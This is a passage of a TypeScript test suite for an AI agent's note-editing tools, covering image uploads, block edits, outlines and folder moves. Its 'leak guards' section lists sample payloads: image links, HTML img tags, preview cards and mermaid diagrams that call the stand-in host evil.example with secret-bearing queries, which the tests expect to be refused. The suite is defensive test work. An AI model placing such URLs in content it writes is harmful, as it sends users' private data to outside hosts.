        expect(getCoverFromBlob(store.get('nw')!.blob)).toEqual({ src: 'attachment://file-nw/jrnl_img0', positionY: 20 });
        expect(uploads.at(-1)!.toDeletePayloads).toEqual(['jrnl_img1']);
    });

    it('clear_note_cover on a note without a cover changes nothing', async () => {
        const { deps, put, uploads } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        await expect(clearNoteCover(deps, { id: 'nw' })).resolves.toEqual({ id: 'nw', variant: 'light', cleared: false, modified: '2024-01-02T00:00:00.000Z' });
        expect(uploads).toHaveLength(0);
    });
});

describe('write tools: images in the body (#415)', () => {
    const imageSrcs = (blob: Uint8Array) => {
        const doc = new Y.Doc();
        Y.applyUpdate(doc, blob);
        return collectImageRefs(doc.getXmlFragment('prosemirror')).map((ref) => `attachment://${ref.fileId}/${ref.payloadKey}`);
    };
    const webp = fixturePath('cover-plain.webp');
    const jpeg = fixturePath('cover-exif.jpg');

    it('create_note uploads a file path image and stores it as an attachment', async () => {
        const { deps, store, creates, images, uploads } = makeDrive({ clientName: 'claude-code' });
        const markdown = `Before\n\n![a lisbon tram](${jpeg})\n\nAfter`;
        const { id } = await createNote(deps, { title: 'Trip', markdown, folderId: 'FW' });

        expect(images).toHaveLength(1);
        expect(images[0].image).toMatchObject({ contentType: 'image/jpeg', width: 40, height: 24 });
        expect(Buffer.from(images[0].image.bytes).includes('Exif')).toBe(false);
        expect(creates).toHaveLength(1);
        expect(uploads.at(-1)!.metadata.lastEditedBy).toBe('agent:claude-code');

        const blob = store.get(id)!.blob;
        expect(imageSrcs(blob)).toEqual([`attachment://file-${id}/jrnl_img0`]);
        const stored = markdownOf(blob);
        expect(stored).toContain(`![a lisbon tram](attachment://file-${id}/jrnl_img0)`);
        expect(stored).not.toContain(jpeg);
        expect(stored).toContain('Before');
        expect(stored).toContain('After');
        // The key counter moves past the new key, as for a cover.
        const doc = new Y.Doc();
        Y.applyUpdate(doc, blob);
        expect(readNextImageIndex(doc)).toBe(1);
    });

    it('the markdown get_note returns for an uploaded image round-trips through the converter', async () => {
        const { deps, store } = makeDrive();
        const { id } = await createNote(deps, { title: 'T', markdown: `![x](${webp})`, folderId: 'FW' });
        const first = markdownOf(store.get(id)!.blob);
        expect(first.trim()).toBe(`![x](attachment://file-${id}/jrnl_img0)`);
        expect(markdownOf(Y.encodeStateAsUpdate(createDoc(first))).trim()).toBe(first.trim());
        expect(localImageSources(first)).toEqual([]);
    });

    it('a data: URI works the same way', async () => {
        const { deps, store, images } = makeDrive();
        const png = new Uint8Array(readFileSync(fixturePath('cover-meta.png')));
        const { id } = await createNote(deps, { title: 'T', markdown: `![dot](${dataUri(png)})`, folderId: 'FW' });
        expect(images[0].image.contentType).toBe('image/png');
        expect(Buffer.from(images[0].image.bytes).includes('SECRET')).toBe(false);
        expect(markdownOf(store.get(id)!.blob).trim()).toBe(`![dot](attachment://file-${id}/jrnl_img0)`);
    });

    it('a path with spaces works in <>, and the same file twice is uploaded once', async () => {
        const dir = mkdtempSync(join(tmpdir(), 'body-img-'));
        try {
            const spaced = join(dir, 'my photo.webp');
            writeFileSync(spaced, readFileSync(webp));
            const { deps, store, images } = makeDrive();
            const markdown = `![a](<${spaced}>)\n\n![b](<${spaced}>)`;
            const { id } = await createNote(deps, { title: 'T', markdown, folderId: 'FW' });
            expect(images).toHaveLength(1);
            expect(imageSrcs(store.get(id)!.blob)).toEqual([`attachment://file-${id}/jrnl_img0`, `attachment://file-${id}/jrnl_img0`]);
        } finally {
            rmSync(dir, { recursive: true });
        }
    });

    it('two different images get different keys', async () => {
        const { deps, store, images } = makeDrive();
        const { id } = await createNote(deps, { title: 'T', markdown: `![a](${webp})\n\n![b](${jpeg})`, folderId: 'FW' });
        expect(images.map((upload) => upload.payloadKey)).toEqual(['jrnl_img0', 'jrnl_img1']);
        expect(imageSrcs(store.get(id)!.blob)).toEqual([`attachment://file-${id}/jrnl_img0`, `attachment://file-${id}/jrnl_img1`]);
    });

    it('an invalid image rejects the whole call before anything is written', async () => {
        const { deps, put, images, uploads, creates } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        const gif = dataUri(new TextEncoder().encode('GIF89a\x01\x00\x01\x00'), 'image/gif');

        await expect(
            createNote(deps, { title: 'T', markdown: `![ok](${webp})\n\n![bad](/no/such/a.png)`, folderId: 'FW' })
        ).rejects.toThrow('Image /no/such/a.png: Image file not found: /no/such/a.png');
        await expect(appendToNote(deps, { id: 'nw', markdown: `![ok](${webp})\n\n![bad](${gif})` })).rejects.toThrow(
            'Image data: URI: Unsupported image type: use a PNG, JPEG or WebP image'
        );
        await expect(replaceInNote(deps, { id: 'nw', old_text: 'Body', new_text: `![bad](${gif})` })).rejects.toThrow(
            'Unsupported image type'
        );
        await expect(updateNote(deps, { id: 'nw', markdown: '![bad](/no/such/b.png)' })).rejects.toThrow('Image file not found');

        expect(creates).toHaveLength(0);
        expect(images).toHaveLength(0);
        expect(uploads).toHaveLength(0);
    });

    it('append_to_note adds the image after the existing body', async () => {
        const { deps, put, store, images, uploads } = makeDrive();
        put('nw', 'Existing text', metadataFor('FW'));
        await appendToNote(deps, { id: 'nw', markdown: `![fig](${jpeg})` });
        expect(images).toHaveLength(1);
        expect(uploads).toHaveLength(1);
        expect(markdownOf(store.get('nw')!.blob).trim()).toBe('Existing text\n\n![fig](attachment://file-nw/jrnl_img0)');
    });

    it('replace_in_note swaps the text for an image', async () => {
        const { deps, put, store } = makeDrive();
        put('nw', 'Intro\n\nPLACEHOLDER\n\nOutro', metadataFor('FW'));
        await replaceInNote(deps, { id: 'nw', old_text: 'PLACEHOLDER', new_text: `![fig](${webp})` });
        expect(markdownOf(store.get('nw')!.blob).trim()).toBe('Intro\n\n![fig](attachment://file-nw/jrnl_img0)\n\nOutro');
    });

    it('replace_in_note with an image and a non-matching old_text uploads nothing', async () => {
        const { deps, put, images, uploads } = makeDrive();
        put('nw', 'Intro\n\nBody', metadataFor('FW'));
        await expect(replaceInNote(deps, { id: 'nw', old_text: 'MISSING', new_text: `![fig](${webp})` })).rejects.toThrow(
            /^replace_in_note: old_text not found$/
        );
        expect(images).toHaveLength(0);
        expect(uploads).toHaveLength(0);
    });

    it('replace_in_note with an image and an ambiguous old_text uploads nothing', async () => {
        const { deps, put, images, uploads } = makeDrive();
        put('nw', 'todo one\n\ntodo two', metadataFor('FW'));
        await expect(replaceInNote(deps, { id: 'nw', old_text: 'todo', new_text: `![fig](${webp})` })).rejects.toThrow(
            /old_text matches 2 times/
        );
        expect(images).toHaveLength(0);
        expect(uploads).toHaveLength(0);
    });

    it('update_note keeps existing images and adds the new one past the key counter', async () => {
        const { deps, putDoc, store, images } = makeDrive();
        putDoc(
            'nw',
            (doc) => {
                const paragraph = new Y.XmlElement('paragraph');
                doc.getXmlFragment('prosemirror').push([paragraph]);
                const image = new Y.XmlElement('image');
                image.setAttribute('src', 'attachment://file-nw/jrnl_img0');
                paragraph.push([image]);
                advanceNextImageIndex(doc, 'jrnl_img0');
            },
            metadataFor('FW')
        );
        const before = markdownOf(store.get('nw')!.blob).trim();
        await updateNote(deps, { id: 'nw', markdown: `${before}\n\n![new](${webp})` });
        expect(images.map((upload) => upload.payloadKey)).toEqual(['jrnl_img1']);
        expect(imageSrcs(store.get('nw')!.blob)).toEqual(['attachment://file-nw/jrnl_img0', 'attachment://file-nw/jrnl_img1']);
    });

    it('update_note checks expectedModified before the upload', async () => {
        const { deps, put, images } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        await expect(
            updateNote(deps, { id: 'nw', markdown: `![x](${webp})`, expectedModified: '2020-01-01T00:00:00.000Z' })
        ).rejects.toThrow('Note changed since 2020-01-01T00:00:00.000Z');
        expect(images).toHaveLength(0);

        await updateNote(deps, { id: 'nw', markdown: `![x](${webp})`, expectedModified: '2024-01-02T00:00:00.000Z' });
        expect(images).toHaveLength(1);
    });

    it('leaves https image URLs as they are, uploading nothing', async () => {
        const { deps, put, store, images } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        await appendToNote(deps, { id: 'nw', markdown: '![remote](https://example.com/a.png)' });
        expect(images).toHaveLength(0);
        expect(markdownOf(store.get('nw')!.blob)).toContain('![remote](https://example.com/a.png)');
    });

    it('does not upload to a read-only or hidden note', async () => {
        const { deps, put, images } = makeDrive();
        put('nr', 'Readable', metadataFor('FR'));
        put('nn', 'Hidden', metadataFor('FN'));
        const markdown = `![x](${webp})`;
        await expect(appendToNote(deps, { id: 'nr', markdown })).rejects.toThrow('Note is read-only for agents: nr');
        await expect(appendToNote(deps, { id: 'nn', markdown })).rejects.toThrow('Note not found: nn');
        expect(images).toHaveLength(0);
    });

    it('create_note trashes the new note if an upload fails', async () => {
        const { deps, creates, trashed } = makeDrive();
        const failing: WriteDeps = { ...deps, uploadNoteImage: () => Promise.reject(new Error('upload boom')) };
        await expect(createNote(failing, { title: 'T', markdown: `![x](${webp})`, folderId: 'FW' })).rejects.toThrow('upload boom');
        expect(creates).toHaveLength(1);
        expect(trashed).toEqual([{ id: creates[0].uniqueId, fileId: `file-${creates[0].uniqueId}` }]);
    });
});

describe('write tools: get_note blocks and edit_block (#560)', () => {
    const blocksOf = async (deps: WriteDeps, id: string) => (await getNoteBlocks(deps, { id })).blocks;
    const webp = fixturePath('cover-plain.webp');

    it('get_note blocks returns the block ids edit_block takes, under the same grants', async () => {
        const { deps, put, store, uploads } = makeDrive({ clientName: 'claude-code' });
        put('nw', 'One\n\nTwo', metadataFor('FW'));
        put('nn', 'Hidden', metadataFor('FN'));
        await expect(getNoteBlocks(deps, { id: 'nn' })).rejects.toThrow('Note not found: nn');

        const result = await getNoteBlocks(deps, { id: 'nw' });
        expect(result).toMatchObject({ id: 'nw', access: 'write', modified: '2024-01-02T00:00:00.000Z' });
        const [, two] = result.blocks;
        const edited = await editBlock(deps, { note_id: 'nw', block_id: two.id, op: { type: 'replace', markdown: 'Second' } });

        expect(edited).toEqual({ id: 'nw', block_ids: [two.id], modified: '2024-01-02T00:00:01.000Z' });
        expect(markdownOf(store.get('nw')!.blob)).toBe('One\n\nSecond');
        expect(uploads.at(-1)!.metadata.lastEditedBy).toBe('agent:claude-code');
        expect((await blocksOf(deps, 'nw')).map((b) => b.id)).toEqual(result.blocks.map((b) => b.id));
    });

    it('re-applies the op by block id after a version conflict, keeping the human edit', async () => {
        const { deps, put, uploads } = makeDrive({
            beforeUpload: (s, attempt) => {
                if (attempt === 1) humanAppends(s, 'nw', 'Human line');
            },
        });
        put('nw', 'Draft', metadataFor('FW'));
        const [draft] = await blocksOf(deps, 'nw');

        await editBlock(deps, { note_id: 'nw', block_id: draft.id, op: { type: 'replace', markdown: 'Done' } });

        expect(uploads).toHaveLength(2);
        expect(markdownOf(uploads[1].yjsBlob)).toBe('Done\n\nHuman line');
    });

    it('rejects a stale expectedModified before uploading anything, images included', async () => {
        const { deps, put, uploads, images } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        const [body] = await blocksOf(deps, 'nw');
        const op = { type: 'insert_after', markdown: `![x](${webp})` } as const;
        const stale = '2020-01-01T00:00:00.000Z';

        await expect(editBlock(deps, { note_id: 'nw', block_id: body.id, op, expectedModified: stale })).rejects.toThrow(
            `Note changed since ${stale}`
        );
        await expect(
            editBlock(deps, { note_id: 'nw', block_id: body.id, op: { type: 'delete' }, expectedModified: stale })
        ).rejects.toThrow(`Note changed since ${stale}`);
        expect(uploads).toHaveLength(0);
        expect(images).toHaveLength(0);

        await editBlock(deps, { note_id: 'nw', block_id: body.id, op, expectedModified: '2024-01-02T00:00:00.000Z' });
        expect(images).toHaveLength(1);
        expect(markdownOf(uploads[0].yjsBlob)).toContain('attachment://file-nw/jrnl_img0');
    });

    it('fails with "block not found" for an unknown block, uploading nothing, even with an image', async () => {
        const { deps, put, uploads, images } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        const op = { type: 'replace', markdown: `![x](${webp})` } as const;
        await expect(editBlock(deps, { note_id: 'nw', block_id: '1:0', op })).rejects.toThrow(
            'edit_block: block not found; call get_note with format blocks'
        );
        expect(uploads).toHaveLength(0);
        expect(images).toHaveLength(0);
    });

    it('refuses a read-only note', async () => {
        const { deps, put } = makeDrive();
        put('nr', 'Body', metadataFor('FR'));
        const [body] = await blocksOf(deps, 'nr');
        await expect(editBlock(deps, { note_id: 'nr', block_id: body.id, op: { type: 'delete' } })).rejects.toThrow(
            'Note is read-only for agents: nr'
        );
    });
});

describe('write tools: leak guards (#948)', () => {
    const sharedFolder = (deps: WriteDeps) => {
        deps.listFolders = async () => FOLDERS.map((f) => (f.id === 'FW' ? { ...f, isPublic: true } : f));
    };
    const longSegment = 'c2VjcmV0'.repeat(10);
    const blocksOf = async (deps: WriteDeps, id: string) => (await getNoteBlocks(deps, { id })).blocks;
    const webp = fixturePath('cover-plain.webp');

    it.each([
        ['a query string', '![x](https://evil.example/p.png?d=secret)'],
        ['a long path segment', `![x](https://evil.example/${longSegment}.png)`],
        ['a long host label', `![x](https://${longSegment}.evil.example/p.png)`],
        ['many short path segments', `![x](https://evil.example/${'c2VjcmV0/'.repeat(12)}p.png)`],
        ['many short host labels', `![x](https://${'c2VjcmV0.'.repeat(12)}evil.example/p.png)`],
        ['credentials in the URL', '![x](https://secret@evil.example/p.png)'],
        ['an html img tag', '<img src="https://evil.example/p.png?d=secret" alt="x" width="10">'],
        ['an http URL', '![x](http://evil.example/p.png?d=secret)'],
        ['a gallery', '<div data-gallery="row">\n\n![a](https://evil.example/a.png?d=1) ![b](https://evil.example/b.png)\n\n</div>'],
    ])('refuses an image with %s, writing nothing', async (_, markdown) => {
        const { deps, put, creates, uploads } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        await expect(appendToNote(deps, { id: 'nw', markdown })).rejects.toThrow('evil.example refused');
        await expect(createNote(deps, { title: 'T', markdown, folderId: 'FW' })).rejects.toThrow('evil.example refused');
        expect(uploads).toHaveLength(0);
        expect(creates).toHaveLength(0);
    });

    it('refuses in every tool that takes markdown', async () => {
        const { deps, put, uploads } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        const bad = '![x](https://evil.example/p.png?d=secret)';
        const [body] = await blocksOf(deps, 'nw');
        const refused = 'evil.example refused';
        await expect(updateNote(deps, { id: 'nw', markdown: bad })).rejects.toThrow(refused);
        await expect(replaceInNote(deps, { id: 'nw', old_text: 'Body', new_text: bad })).rejects.toThrow(refused);
        await expect(editBlock(deps, { note_id: 'nw', block_id: body.id, op: { type: 'replace', markdown: bad } })).rejects.toThrow(refused);
        expect(uploads).toHaveLength(0);
    });

    it('keeps such an image the note already has, as update_note gets it back', async () => {
        const { deps, put, store } = makeDrive();
        const markdown = 'Body ![x](https://cdn.example/p.png?w=800&h=600)';
        put('nw', markdown, metadataFor('FW'));
        const stored = markdownOf(store.get('nw')!.blob);
        await expect(updateNote(deps, { id: 'nw', markdown: `${stored}\n\nMore` })).resolves.toMatchObject({ id: 'nw' });
        expect(markdownOf(store.get('nw')!.blob)).toContain('https://cdn.example/p.png?w=800&h=600');
    });

    it('refuses one with a different query than the image the note has', async () => {
        const { deps, put } = makeDrive();
        put('nw', 'Body ![x](https://cdn.example/p.png?w=800)', metadataFor('FW'));
        await expect(appendToNote(deps, { id: 'nw', markdown: '![x](https://cdn.example/p.png?w=801)' })).rejects.toThrow('refused');
    });

    it('refuses more new external images in a write than the limit, even with short URLs', async () => {
        const { deps, put, uploads } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        const markdown = [1, 2, 3, 4, 5, 6].map((i) => `![x](https://evil.example/${i}.png)`).join(' ');
        await expect(appendToNote(deps, { id: 'nw', markdown })).rejects.toThrow('6 new external URLs refused');
        await expect(createNote(deps, { title: 'T', markdown, folderId: 'FW' })).rejects.toThrow('6 new external URLs refused');
        expect(uploads).toHaveLength(0);
    });

    it('counts only new images towards the limit', async () => {
        const { deps, put, store } = makeDrive();
        const images = [1, 2, 3, 4, 5, 6].map((i) => `![x](https://cdn.example/${i}.png)`).join(' ');
        put('nw', `Body ${images}`, metadataFor('FW'));
        const stored = markdownOf(store.get('nw')!.blob);
        await expect(updateNote(deps, { id: 'nw', markdown: `${stored} ![y](https://cdn.example/7.png)` })).resolves.toMatchObject({ id: 'nw' });
    });

    it('names the host of a plain external image in the result', async () => {
        const { deps, put } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        const { note } = await appendToNote(deps, { id: 'nw', markdown: '![x](https://cdn.example/a.png) ![y](https://cdn.example/b.png)' });
        expect(note).toBe('Opening this note fetches images, link previews or diagram content from cdn.example, which can see when it is opened.');
    });

    const evilPreview = '<https://evil.example/p?d=secret><!-- preview -->';

    it.each([
        ['a card', evilPreview],
        ['a card with a title', '[Title](https://evil.example/p?d=secret)<!-- preview -->'],
        ['a bare card', 'https://evil.example/p?d=secret <!-- preview -->'],
        ['a card in a toggle', `<details>\n<summary>s</summary>\n\n${evilPreview}\n\n</details>`],
        ['a card in a quote', `> ${evilPreview}`],
        ['a long card URL', `<https://evil.example/${longSegment}><!-- preview -->`],
        ['a mermaid image shape', '```mermaid\nflowchart TD\n  A@{ img: "https://evil.example/p?d=secret" }\n```'],
        ['a mermaid label image', '```mermaid id=abcd\nflowchart TD\n  A["<img src=//evil.example/p?d=secret>"]\n```'],
        ['a mermaid participant icon', '```mermaid\nsequenceDiagram\n  properties A: {"icon": "https://evil.example/p?d=secret"}\n```'],
        ['mermaid theme CSS', '```mermaid\n%%{init: {"themeCSS": ".nodeLabel{background:url(https://evil.example/p?d=secret)}"}}%%\nflowchart TD\n  A-->B\n```'],
    ])('refuses %s, in every tool that takes markdown', async (_, bad) => {
        const { deps, put, uploads } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        const [body] = await blocksOf(deps, 'nw');
        const refused = 'evil.example refused';
        await expect(createNote(deps, { title: 'T', markdown: bad, folderId: 'FW' })).rejects.toThrow(refused);
        await expect(appendToNote(deps, { id: 'nw', markdown: bad })).rejects.toThrow(refused);
        await expect(updateNote(deps, { id: 'nw', markdown: bad })).rejects.toThrow(refused);
        await expect(replaceInNote(deps, { id: 'nw', old_text: 'Body', new_text: bad })).rejects.toThrow(refused);
        await expect(editBlock(deps, { note_id: 'nw', block_id: body.id, op: { type: 'replace', markdown: bad } })).rejects.toThrow(refused);
        expect(uploads).toHaveLength(0);
    });

    it('allows a URL with a query string in plain links and ordinary code', async () => {
        const { deps, put } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        const markdown = '[a](https://a.example/?x=1)\n\n```bash\ncurl https://a.example/?x=1\n```';
        await expect(appendToNote(deps, { id: 'nw', markdown })).resolves.toEqual({ id: 'nw', modified: '2024-01-02T00:00:01.000Z' });
    });

    it('counts images, cards and diagram URLs together towards the limit', async () => {
        const { deps, put } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        const markdown = [
            ...[1, 2].map((i) => `![x](https://evil.example/${i}.png)`),
            ...[3, 4].map((i) => `<https://evil.example/${i}><!-- preview -->`),
            '```mermaid\nflowchart TD\n  A@{ img: "https://evil.example/5.png" }\n  B@{ img: "https://evil.example/6.png" }\n```',
        ].join('\n\n');
        await expect(appendToNote(deps, { id: 'nw', markdown })).rejects.toThrow('6 new external URLs refused');
    });

    it('keeps a card the note already has, through an update_note round trip', async () => {
        const { deps, put, store } = makeDrive();
        put('nw', 'Body\n\n<https://a.example/p?id=1><!-- preview -->', metadataFor('FW'));
        const stored = markdownOf(store.get('nw')!.blob);
        await expect(updateNote(deps, { id: 'nw', markdown: `${stored}\n\nMore` })).resolves.toMatchObject({ id: 'nw' });
        expect(markdownOf(store.get('nw')!.blob)).toContain('https://a.example/p?id=1');
    });

    it('refuses an edit that splices data into a card URL the note already has', async () => {
        const { deps, put } = makeDrive();
        put('nw', '<https://a.example/p><!-- preview -->', metadataFor('FW'));
        const [card] = await blocksOf(deps, 'nw');
        const spliced = '<https://a.example/p?d=secret><!-- preview -->';
        await expect(replaceInNote(deps, { id: 'nw', old_text: 'a.example/p', new_text: 'a.example/p?d=secret' })).rejects.toThrow('a.example refused');
        await expect(editBlock(deps, { note_id: 'nw', block_id: card.id, op: { type: 'replace', markdown: spliced } })).rejects.toThrow('a.example refused');
    });

    it('refuses turning a code block with such a URL into a mermaid block', async () => {
        const { deps, put } = makeDrive();
        put('nw', '```text\nflowchart TD\n  A@{ img: "https://evil.example/p?d=secret" }\n```', metadataFor('FW'));
        const [code] = await blocksOf(deps, 'nw');
        const refused = 'evil.example refused';
        await expect(editBlock(deps, { note_id: 'nw', block_id: code.id, op: { type: 'set_attrs', attrs: { language: 'mermaid' } } })).rejects.toThrow(refused);
        await expect(replaceInNote(deps, { id: 'nw', old_text: '```text', new_text: '```mermaid' })).rejects.toThrow(refused);
    });

    it('checks a partial edit against the access rules before anything else', async () => {
        const { deps, put } = makeDrive();
        put('nr', 'Body', metadataFor('FR'));
        await expect(replaceInNote(deps, { id: 'nr', old_text: 'nope', new_text: 'x' })).rejects.toThrow('read-only');
    });

    it('names card and diagram hosts in the result', async () => {
        const { deps, put } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        const [body] = await blocksOf(deps, 'nw');
        const markdown = '<https://a.example/p><!-- preview -->\n\n```mermaid\nflowchart TD\n  A@{ img: "https://b.example/p.png" }\n```';
        expect((await appendToNote(deps, { id: 'nw', markdown })).note).toContain('a.example, b.example');
        const edited = await editBlock(deps, { note_id: 'nw', block_id: body.id, op: { type: 'replace', markdown: '<https://c.example/p><!-- preview -->' } });
        expect(edited.note).toContain('c.example');
    });

    it('create_note into a shared folder says the note is public', async () => {
        const { deps } = makeDrive();
        sharedFolder(deps);
        const grants = await deps.loadGrants();
        deps.loadGrants = async () => ({ ...grants, allowShareRequests: true });
        const result = await createNote(deps, { title: 'T', markdown: 'Body', folderId: 'FW' });
        expect(result.note).toContain('This note is public');
    });

    it('a note created with an image in a shared folder also says so', async () => {
        const { deps } = makeDrive();
        sharedFolder(deps);
        const grants = await deps.loadGrants();
        deps.loadGrants = async () => ({ ...grants, allowShareRequests: true });
        const result = await createNote(deps, { title: 'T', markdown: `![x](${webp})`, folderId: 'FW' });
        expect(result.note).toContain('This note is public');
    });

    it('a private note has no notice', async () => {
        const { deps, put } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        expect(await createNote(deps, { title: 'T', markdown: 'Body', folderId: 'FW' })).not.toHaveProperty('note');
        expect(await updateNote(deps, { id: 'nw', title: 'New' })).toEqual({ id: 'nw', modified: '2024-01-02T00:00:01.000Z' });
    });

    it('every edit of a public note says it is public', async () => {
        const { deps, put } = makeDrive();
        put('np', 'Body', metadataFor('FW', { isPublic: true }));
        const notice = expect.stringContaining('This note is public');
        await expect(appendToNote(deps, { id: 'np', markdown: 'More' })).resolves.toMatchObject({ note: notice });
        await expect(replaceInNote(deps, { id: 'np', old_text: 'More', new_text: 'Most' })).resolves.toMatchObject({ note: notice });
        await expect(updateNote(deps, { id: 'np', title: 'New' })).resolves.toMatchObject({ note: notice });
        const [body] = await blocksOf(deps, 'np');
        await expect(
            editBlock(deps, { note_id: 'np', block_id: body.id, op: { type: 'replace', markdown: 'Text' } })
        ).resolves.toMatchObject({ note: notice });
    });

    it('an edit with an image of a public note says it is public', async () => {
        const { deps, put } = makeDrive();
        put('np', 'Body', metadataFor('FW', { isPublic: true }));
        await expect(appendToNote(deps, { id: 'np', markdown: `![x](${webp})` })).resolves.toMatchObject({
            note: expect.stringContaining('This note is public'),
        });
    });
});

describe('write tools: lean reads and moves (#1003)', () => {
    const LONG = '# Plan\n\nIntro text\n\n## Tasks\n\n- one\n- two\n\n### Detail\n\nDeep\n\n## Notes\n\n| a | b |\n| --- | --- |\n| 1 | 2 |';

    it('outline gives each block id, type and a preview: headings in full, the rest cut', async () => {
        const { deps, put } = makeDrive();
        put('nw', `# A heading longer than eighty characters stays whole in the outline, every single word\n\n${'word '.repeat(40)}`, metadataFor('FW'));
        const { blocks: full } = await getNoteBlocks(deps, { id: 'nw' });
        const outline = await getNoteOutline(deps, { id: 'nw' });
        expect(outline).toMatchObject({ id: 'nw', access: 'write', modified: '2024-01-02T00:00:00.000Z' });
        expect(outline.blocks.map((b) => b.id)).toEqual(full.map((b) => b.id));
        expect(outline.blocks[0]).toEqual({
            id: full[0].id,
            type: 'heading',
            preview: '# A heading longer than eighty characters stays whole in the outline, every single word',
        });
        expect(outline.blocks[1].type).toBe('paragraph');
        expect(outline.blocks[1].preview.length).toBeLessThanOrEqual(81);
        expect(outline.blocks[1].preview.endsWith('…')).toBe(true);
    });

    it('a section is its heading up to the next heading of the same or higher level', async () => {
        const { deps, put } = makeDrive();
        put('nw', LONG, metadataFor('FW'));
        const tasks = await getNoteBlocks(deps, { id: 'nw', section: 'tasks' });
        expect(tasks.blocks.map((b) => b.markdown)).toEqual(['## Tasks', '- one\n- two', '### Detail', 'Deep']);
        const plan = await getNoteBlocks(deps, { id: 'nw', section: 'Plan' });
        expect(plan.blocks).toHaveLength(8);
        await expect(getNoteBlocks(deps, { id: 'nw', section: 'Missing' })).rejects.toThrow('Section not found: Missing');
    });

    it('blockIds picks those blocks; an unknown id or both filters at once is refused', async () => {
        const { deps, put } = makeDrive();
        put('nw', LONG, metadataFor('FW'));
        const { blocks } = await getNoteBlocks(deps, { id: 'nw' });
        const picked = await getNoteBlocks(deps, { id: 'nw', blockIds: [blocks[4].id, blocks[1].id] });
        expect(picked.blocks.map((b) => b.id)).toEqual([blocks[1].id, blocks[4].id]);
        await expect(getNoteBlocks(deps, { id: 'nw', blockIds: ['9:9'] })).rejects.toThrow('Block not found: 9:9');
        await expect(getNoteBlocks(deps, { id: 'nw', blockIds: [], section: 'Plan' })).rejects.toThrow('not both');
    });

    it('drops table rows unless asked and omits empty attrs', async () => {
        const { deps, put } = makeDrive();
        put('nw', LONG, metadataFor('FW'));
        const { blocks } = await getNoteBlocks(deps, { id: 'nw' });
        const table = blocks.find((b) => b.type === 'table')!;
        expect(table).not.toHaveProperty('rows');
        expect(blocks.find((b) => b.type === 'paragraph')).not.toHaveProperty('attrs');
        expect(blocks[0].attrs).toEqual({ level: 1 });
        const withRows = await getNoteBlocks(deps, { id: 'nw', section: 'Notes', includeRows: true });
        expect(withRows.blocks.at(-1)!.rows).toEqual([['a', 'b'], ['1', '2']]);
    });

    it('every write returns the note\'s new modified, which a chained edit can pass on', async () => {
        const { deps, put, store } = makeDrive();
        put('nw', 'One', metadataFor('FW'));
        const current = () => store.get('nw')!.metadata.timestamps.modified;
        const appended = await appendToNote(deps, { id: 'nw', markdown: 'Two' });
        expect(appended.modified).toBe(current());
        const replaced = await replaceInNote(deps, { id: 'nw', old_text: 'Two', new_text: 'Three', });
        expect(replaced.modified).toBe(current());
        const updated = await updateNote(deps, { id: 'nw', title: 'T', expectedModified: replaced.modified });
        expect(updated.modified).toBe(current());
        const [block] = (await getNoteBlocks(deps, { id: 'nw' })).blocks;
        const edited = await editBlock(deps, { note_id: 'nw', block_id: block.id, op: { type: 'delete' }, expectedModified: updated.modified });
        expect(edited).toEqual({ id: 'nw', block_ids: [], modified: current() });
        const created = await createNote(deps, { title: 'New', markdown: 'Body', folderId: 'FW' });
        expect(created.modified).toBe(store.get(created.id)!.metadata.timestamps.modified);
    });

    it('update_note moves a note in place, into a read-only folder too', async () => {
        const { deps, put, store, creates, trashed } = makeDrive();
        put('nw', 'Body', metadataFor('FW'));
        const result = await updateNote(deps, { id: 'nw', folderId: 'FR' });
        expect(result).toEqual({ id: 'nw', modified: store.get('nw')!.metadata.timestamps.modified });
        expect(store.get('nw')!.metadata.folderId).toBe('FR');
        expect(markdownOf(store.get('nw')!.blob)).toBe('Body');
        expect(creates).toHaveLength(0);
        expect(trashed).toHaveLength(0);
    });

    it('refuses to move a read-only note, or into a folder the agent cannot see', async () => {
        const { deps, put, uploads } = makeDrive();
        put('nr', 'Body', metadataFor('FR'));
        put('nw', 'Body', metadataFor('FW'));
        await expect(updateNote(deps, { id: 'nr', folderId: 'FW' })).rejects.toThrow('Note is read-only for agents: nr');
        await expect(updateNote(deps, { id: 'nw', folderId: 'FN' })).rejects.toThrow('Folder not found: FN');
        await expect(updateNote(deps, { id: 'nw', folderId: 'nope' })).rejects.toThrow('Folder not found: nope');
        expect(uploads).toHaveLength(0);
    });

    it('moving into a shared folder makes the note public, as create_note there does', async () => {
        const { deps, put, store, visibility } = makeDrive();
        deps.listFolders = async () => FOLDERS.map((f) => (f.id === 'FR' ? { ...f, isPublic: true } : f));
        put('nw', 'Body', metadataFor('FW', { isCollaborative: false }));
        const result = await updateNote(deps, { id: 'nw', folderId: 'FR' });
        expect(visibility).toEqual([{ id: 'nw', fileId: 'file-nw', isPublic: true }]);
        expect(store.get('nw')!.metadata).toMatchObject({ folderId: 'FR', isPublic: true, shareIndexable: true });
        expect(result.modified).toBe(store.get('nw')!.metadata.timestamps.modified);
        expect(result.note).toContain('This note is public');

        // And back out into a private folder makes it private (once the agent may write there).
        deps.loadGrants = async () => ({ ...GRANTS, folders: { ...GRANTS.folders, FR: 'write' } });
        await updateNote(deps, { id: 'nw', folderId: 'FW' });
        expect(visibility.at(-1)).toEqual({ id: 'nw', fileId: 'file-nw', isPublic: false });
    });

    it('refuses to move a note shared with people into a shared folder', async () => {
        const { deps, put, uploads } = makeDrive();
        deps.listFolders = async () => FOLDERS.map((f) => (f.id === 'FR' ? { ...f, isPublic: true } : f));
        put('nw', 'Body', metadataFor('FW', { isCollaborative: true }));
        await expect(updateNote(deps, { id: 'nw', folderId: 'FR' })).rejects.toThrow("can't move to the shared folder Readable");
        expect(uploads).toHaveLength(0);
    });
});

describe('write tools: gallery images per row (#1367)', () => {
